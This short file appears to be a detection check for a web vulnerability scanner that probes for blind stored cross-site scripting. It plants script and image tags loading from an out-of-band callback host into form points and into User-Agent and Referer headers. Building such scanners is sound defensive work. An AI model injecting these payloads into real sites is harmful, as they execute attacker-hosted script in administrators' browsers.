// Blind cross-site scripting (CWE-79): a payload that only runs when a back-office user or a
// bot views the stored value contacts {{oast:xss-blind}} (filed when the hit arrives).

fn check(ex) {
    let payloads = kg_take(["\"'><script src=//{{oast:xss-blind}}/k.js></script>", "\"'><img src=//{{oast:xss-blind}}/k.png>"]);
    for p in kg_points(ex, 15) {
        for q in payloads {
            kg_blind(ex.id, p.id, p.value + q, #{});
        }
    }
    for q in payloads {
        kg_blind(ex.id, "", "", #{set_header: ["User-Agent: " + q, "Referer: " + q]});
    }
    []
}
